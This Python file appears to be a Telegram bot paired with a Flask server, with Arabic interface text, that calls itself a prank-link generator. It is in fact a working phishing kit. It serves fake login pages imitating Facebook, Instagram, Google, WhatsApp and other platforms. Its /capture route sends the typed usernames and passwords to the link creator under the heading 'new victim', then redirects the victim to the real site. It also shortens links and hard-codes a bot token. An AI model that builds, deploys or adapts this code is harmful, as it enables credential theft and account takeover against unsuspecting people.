# language: Python, file: bot_server.py, runtime: Python 3, target: Flask + pyTelegramBotAPI
import os
import json
import base64
import threading
import requests
from datetime import datetime
from flask import Flask, request, render_template_string, redirect, send_from_directory
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# ================= الإعدادات =================
BOT_TOKEN = "1919645767:AAHQY6911NN3MfELUdpJcjOhU3f7A07z5sY"
YOUR_ID = 1299049275

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

BOT_MODE = "open"
USERS_FILE = "users.json"


def load_users():
    if os.path.exists(USERS_FILE):
        try:
            with open(USERS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {}
    return {}


def save_users(users):
    try:
        with open(USERS_FILE, "w", encoding="utf-8") as f:
            json.dump(users, f, ensure_ascii=False, indent=4)
    except Exception as e:
        print(f"Error saving users: {e}")


# ================= المنصات (روابط فيديو MP4) =================
PLATFORMS = {
    "facebook":  {"name": "فيسبوك",    "emoji": "📘", "color": "#1877f2", "bg": "#f0f2f5", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://m.facebook.com"},
    "instagram": {"name": "إنستغرام",  "emoji": "📸", "color": "#0095f6", "bg": "#fafafa", "logo": "https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg", "video": "/video/instagram_bg.mp4", "real_url": "https://www.instagram.com"},
    "snapchat":  {"name": "سناب شات",  "emoji": "👻", "color": "#fffc00", "bg": "#fffc00", "logo": "https://upload.wikimedia.org/wikipedia/en/c/c4/Snapchat_logo.svg", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://web.snapchat.com"},
    "telegram":  {"name": "تيليجرام",   "emoji": "✈️", "color": "#0088cc", "bg": "#f5f5f5", "logo": "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://web.telegram.org"},
    "tiktok":    {"name": "تيك توك",   "emoji": "🎵", "color": "#fe2c55", "bg": "#000000", "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://www.tiktok.com"},
    "whatsapp":  {"name": "واتساب",    "emoji": "💚", "color": "#25d366", "bg": "#ece5dd", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://web.whatsapp.com"},
    "twitter":   {"name": "تويتر (X)", "emoji": "🐦", "color": "#1da1f2", "bg": "#ffffff", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6f/Logo_of_Twitter.svg", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://twitter.com"},
    "youtube":   {"name": "يوتيوب",    "emoji": "▶️", "color": "#ff0000", "bg": "#ffffff", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/09/YouTube_full-color_icon_%282017%29.svg", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://m.youtube.com"},
    "linkedin":  {"name": "لينكد إن",  "emoji": "💼", "color": "#0a66c2", "bg": "#f3f2ef", "logo": "https://upload.wikimedia.org/wikipedia/commons/c/ca/LinkedIn_logo_initials.png", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://www.linkedin.com"},
    "pinterest": {"name": "بنترست",    "emoji": "📍", "color": "#e60023", "bg": "#ffffff", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/08/Pinterest-logo.png", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://www.pinterest.com"},
    "google":    {"name": "جوجل",      "emoji": "🔍", "color": "#4285f4", "bg": "#ffffff", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/53/Google_%22G%22_Logo.svg", "video": "https://cdn.pixabay.com/video/2023/10/09/184533-874270310_large.mp4", "real_url": "https://accounts.google.com"}
}

# ================= كود البوت =================
def encode_payload(page, chat_id):
    data = {"page": page, "chat_id": chat_id, "time": datetime.now().isoformat()}
    return base64.urlsafe_b64encode(json.dumps(data, ensure_ascii=False).encode()).decode()


def decode_payload(t):
    try:
        return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except Exception:
        return None


def shorten_url(url):
    try:
        res = requests.get(f"https://tinyurl.com/api-create.php?url={url}", timeout=5)
        if res.status_code == 200:
            return res.text
    except Exception:
        pass
    return url


# ================= لوحة التحكم =================
@bot.message_handler(func=lambda m: m.text in ["لوحة التحكم", "التحكم"] and m.chat.id == YOUR_ID)
def control_panel(m):
    text = "⚙️ <b>مرحباً بك في لوحة التحكم</b>\n\nيمكنك التحكم بحالة البوت من الأزرار بالأسفل 👇"
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.add(
        KeyboardButton("🔒 قفل البوت"),
        KeyboardButton("🔓 فتح البوت"),
        KeyboardButton("🚧 وضع الصيانة"),
        KeyboardButton("📊 الإحصائيات")
    )
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)


@bot.message_handler(func=lambda m: m.text == "📊 الإحصائيات" and m.chat.id == YOUR_ID)
def show_stats(m):
    users = load_users()
    count = len(users)
    text = f"📊 <b>إحصائيات البوت:</b>\n\n👥 عدد الأشخاص الذين دخلوا البوت: <b>{count}</b>"
    bot.send_message(m.chat.id, text, parse_mode="HTML")


@bot.message_handler(func=lambda m: m.text == "🔒 قفل البوت" and m.chat.id == YOUR_ID)
def lock_bot(m):
    global BOT_MODE
    if m.chat.id == YOUR_ID:
        BOT_MODE = "locked"
        bot.send_message(m.chat.id, "🔒 تم قفل البوت. الآن لا يمكن لأحد استخدامه غيرك.")


@bot.message_handler(func=lambda m: m.text == "🚧 وضع الصيانة" and m.chat.id == YOUR_ID)
def maintenance_bot(m):
    global BOT_MODE
    if m.chat.id == YOUR_ID:
        BOT_MODE = "maintenance"
        bot.send_message(m.chat.id, "🚧 تم تفعيل وضع الصيانة. الآن البوت يظهر للجميع كأنه في صيانة.")


@bot.message_handler(func=lambda m: m.text == "🔓 فتح البوت" and m.chat.id == YOUR_ID)
def unlock_bot(m):
    global BOT_MODE
    if m.chat.id == YOUR_ID:
        BOT_MODE = "open"
        bot.send_message(m.chat.id, "🔓 تم فتح البوت للجميع. الآن يمكن لأي شخص استخدامه.")


# ================= أوامر البوت الأساسية =================
@bot.message_handler(commands=["start"])
def start(m):
    if m.chat.id != YOUR_ID:
        if BOT_MODE == "locked":
            bot.send_message(m.chat.id, "⛔ عذراً، البوت مغلق حالياً من قبل الإدارة.")
            return
        elif BOT_MODE == "maintenance":
            bot.send_message(m.chat.id, "🚧 عذراً، البوت في وضع الصيانة حالياً. يرجى المحاولة لاحقاً.")
            return

    users = load_users()
    user_id_str = str(m.chat.id)

    if user_id_str not in users and m.chat.id != YOUR_ID:
        users[user_id_str] = {
            "name": m.from_user.first_name,
            "username": f"@{m.from_user.username}" if m.from_user.username else "لا يوجد",
            "date": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        save_users(users)

        notify_msg = (
            f"🔔 <b>دخل شخص جديد للبوت!</b>\n\n"
            f"👤 الاسم: <b>{m.from_user.first_name}</b>\n"
            f"🆔 الإيدي: <code>{m.chat.id}</code>\n"
            f"🔗 اليوزر: {users[user_id_str]['username']}"
        )
        try:
            bot.send_message(YOUR_ID, notify_msg, parse_mode="HTML")
        except Exception:
            pass

    PHOTO_URL = "https://i.postimg.cc/JhFZSXqn/6d2be1c3fa60251c7eb6d3ce3af02900.jpg"
    caption = "🎭 <b>مرحباً بك في بوت الروابط المزحة!</b>\n\nأنشئ روابط مزورة للمزح مع أصدقائك 😂\nاختر المنصة من الأزرار بالأسفل 👇"

    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    buttons = [KeyboardButton(f"{info['emoji']} {info['name']}") for info in PLATFORMS.values()]
    kb.add(*buttons)

    try:
        bot.send_photo(m.chat.id, photo=PHOTO_URL, caption=caption, parse_mode="HTML", reply_markup=kb)
    except Exception:
        bot.send_message(m.chat.id, caption, parse_mode="HTML", reply_markup=kb)


@bot.message_handler(func=lambda m: any(info["name"] in m.text for info in PLATFORMS.values()))
def choose_platform(m):
    if m.chat.id != YOUR_ID:
        if BOT_MODE == "locked":
            return
        elif BOT_MODE == "maintenance":
            bot.send_message(m.chat.id, "🚧 البوت في وضع الصيانة.")
            return

    page = next((key for key, info in PLATFORMS.items() if info["name"] in m.text), None)
    if not page:
        return

    token = encode_payload(page, m.chat.id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    long_link = f"{base_url}/p/{page}?t={token}"

    text = f"🎭 <b>تم التوليد!</b>\n\n{PLATFORMS[page]['emoji']} المنصة: <b>{PLATFORMS[page]['name']}</b>\n\n🔗 <code>{long_link}</code>\n\n<i>اضغط على (اختصار الرابط) لاختصاره تلقائياً.</i>"

    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📋 فتح الرابط", url=long_link))
    kb.add(InlineKeyboardButton("✂️ اختصار الرابط", callback_data=f"short_{page}"))
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)


@bot.callback_query_handler(func=lambda call: call.data.startswith("short_"))
def callback_shorten(call):
    if call.message.chat.id != YOUR_ID:
        if BOT_MODE == "locked":
            bot.answer_callback_query(call.id, "⛔ البوت مغلق.")
            return
        elif BOT_MODE == "maintenance":
            bot.answer_callback_query(call.id, "🚧 البوت في صيانة.")
            return

    bot.answer_callback_query(call.id, "⏳ جاري الاختصار...")
    page = call.data.replace("short_", "")
    token = encode_payload(page, call.message.chat.id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    long_link = f"{base_url}/p/{page}?t={token}"
    short_link = shorten_url(long_link)

    new_text = f"🎭 <b>تم التوليد والاختصار!</b>\n\n{PLATFORMS[page]['emoji']} المنصة: <b>{PLATFORMS[page]['name']}</b>\n\n🔗 <code>{short_link}</code>"
    bot.edit_message_text(chat_id=call.message.chat.id, message_id=call.message.message_id, text=new_text, parse_mode="HTML", reply_markup=None)


# ================= الصفحات =================
@app.route("/video/instagram_bg.mp4")
def serve_ig_video():
    for fname in ["Neon_gradients_and_light_waves_4b71bb85.mp4", "instagram_bg.mp4"]:
        if os.path.exists(fname):
            return send_from_directory(".", fname, mimetype="video/mp4")
        static_path = os.path.join("static", fname)
        if os.path.exists(static_path):
            return send_from_directory("static", fname, mimetype="video/mp4")
    return "Video not found", 404


@app.route("/p/<platform>")
def show_platform(platform):
    if platform not in PLATFORMS:
        return "Not Found", 404
    info = PLATFORMS[platform]
    token = request.args.get("t", "")
    html = f"""
    <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Welcome</title>
    <style>body{{background:{info['bg']};font-family:Arial,sans-serif;display:flex;flex-direction:column;justify-content:center;align-items:center;height:100vh;margin:0}}
    .box{{background:#fff;padding:40px;border-radius:8px;width:320px;text-align:center;box-shadow:0 4px 15px rgba(0,0,0,.1)}}
    .logo{{width:80px;margin-bottom:20px}}
    h2{{font-size:18px;color:#333;margin-bottom:30px;}}
    button{{width:100%;padding:14px;background:{info['color']};color:#fff;border:none;border-radius:6px;font-size:16px;font-weight:bold;cursor:pointer}}
    </style></head>
    <body><div class="box"><img src="{info['logo']}" class="logo">
    <h2>{info['emoji']} مرحباً بك، اضغط بالأسفل للمتابعة</h2>
    <a href="/login/{platform}?t={token}" style="text-decoration:none;">
    <button>دخول إلى {info['name']}</button>
    </a>
    </div></body></html>
    """
    return html


@app.route("/login/<platform>")
def show_login(platform):
    if platform not in PLATFORMS:
        return "Not Found", 404
    info = PLATFORMS[platform]
    token = request.args.get("t", "")

    html = f"""
    <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
    <style>
    body{{
        font-family:Arial,sans-serif; margin:0; padding:0; height:100vh; width:100vw;
        display:flex; justify-content:center; align-items:center;
        overflow: hidden; background:#000;
    }}
    .video-bg {{
        position: fixed;
        top: 0; left: 0;
        width: 100vw; height: 100vh;
        z-index: -2;
        object-fit: cover;
        pointer-events: none;
    }}
    .overlay {{
        position: fixed; top: 0; left: 0; width: 100vw; height: 100vh;
        background: rgba(0,0,0,0.22); z-index: -1;
    }}
    .box{{
        background: rgba(255, 255, 255, 0.28);
        backdrop-filter: blur(12px);
        -webkit-backdrop-filter: blur(12px);
        border: 1px solid rgba(255, 255, 255, 0.45);
        padding: 40px; border-radius: 16px; width: 340px; max-width: 90vw; text-align: center;
        box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35); z-index: 1; position: relative;
    }}
    .logo{{width:70px;margin-bottom:20px}}
    input{{
        width:100%; padding:12px; margin-bottom:10px;
        background: rgba(255, 255, 255, 0.35);
        color: #fff;
        border: 1px solid rgba(255, 255, 255, 0.55);
        border-radius: 8px; box-sizing: border-box;
        outline: none;
    }}
    input::placeholder {{
        color: rgba(255, 255, 255, 0.85);
    }}
    button{{width:100%;padding:12px;background:{info['color']};color:#fff;border:none;border-radius:8px;font-weight:bold;cursor:pointer}}
    .msg{{color:#ff6b6b;font-size:13px;display:none;margin-bottom:10px;text-align:left;font-weight:bold;text-shadow:0 1px 2px rgba(0,0,0,0.6);}}
    </style></head>
    <body>

    <video id="bgVideo" class="video-bg" src="{info['video']}" autoplay loop muted playsinline webkit-playsinline preload="auto"></video>
    <div class="overlay"></div>

    <div class="box"><img src="{info['logo']}" class="logo">
    <form method="POST" action="/capture" onsubmit="return validateForm()">
    <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
    <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
    <input type="hidden" name="t" value="{token}">
    <input type="text" name="user" id="user" placeholder="البريد الإلكتروني أو رقم الهاتف" required>
    <input type="password" name="pass" id="pass" placeholder="كلمة المرور" required>
    <button type="submit">تسجيل الدخول</button>
    </form></div>
    <script>
    (function() {{
        var v = document.getElementById("bgVideo");
        if (v) {{
            v.muted = true;
            var p = v.play();
            if (p && p.catch) {{ p.catch(function(){{}}); }}
            document.addEventListener("touchstart", function() {{
                if (v.paused) {{ v.play().catch(function(){{}}); }}
            }}, {{ once: true }});
        }}
    }})();
    function validateForm() {{
        var user = document.getElementById("user").value;
        var pass = document.getElementById("pass").value;
        var isValid = true;
        document.getElementById("err_user").style.display = "none";
        document.getElementById("err_pass").style.display = "none";
        var isEmail = user.includes("@");
        var isPhone = /^[0-9]+$/.test(user);
        if (!isEmail && !isPhone) {{
            document.getElementById("err_user").style.display = "block";
            isValid = false;
        }}
        if (pass.length < 8) {{
            document.getElementById("err_pass").style.display = "block";
            isValid = false;
        }}
        return isValid;
    }}
    </script></body></html>
    """
    return html


@app.route("/capture", methods=["POST"])
def capture():
    token = request.form.get("t", "")
    user = request.form.get("user", "")
    pwd = request.form.get("pass", "")
    data = decode_payload(token) or {}
    page = data.get("page", "facebook")
    msg = f"🎭 <b>ضحية جديدة!</b>\n\n📱 المنصة: <b>{PLATFORMS.get(page, {}).get('name', page)}</b>\n📝 كتب: <code>{user}</code>\n🔑 الباسوورد: <code>{pwd}</code>"
    target = data.get("chat_id")
    if target:
        bot.send_message(target, msg, parse_mode="HTML")
    real_url = PLATFORMS.get(page, {}).get("real_url", "https://google.com")
    platform_name = PLATFORMS.get(page, {}).get("name", "المنصة")
    return f"""
    <html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="refresh" content="3;url={real_url}">
    <title>تم تسجيل الدخول</title>
    <style>body{{font-family:Arial,sans-serif;display:flex;flex-direction:column;justify-content:center;align-items:center;height:100vh;margin:0;background:#f9f9f9;color:#333}}
    .success-box{{background:#fff;padding:40px;border-radius:10px;box-shadow:0 4px 15px rgba(0,0,0,.1);text-align:center;width:300px}}
    .check{{font-size:50px;color:#4CAF50;margin-bottom:20px}}
    h2{{margin:0 0 10px 0;font-size:22px}} p{{color:#666;font-size:14px;margin:0}}</style></head>
    <body><div class="success-box">
    <div class="check">✔</div>
    <h2>تم تسجيل الدخول بنجاح</h2>
    <p>جاري تحويلك إلى {platform_name}...</p>
    </div></body></html>
    """


if __name__ == "__main__":
    threading.Thread(target=bot.infinity_polling, daemon=True).start()
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
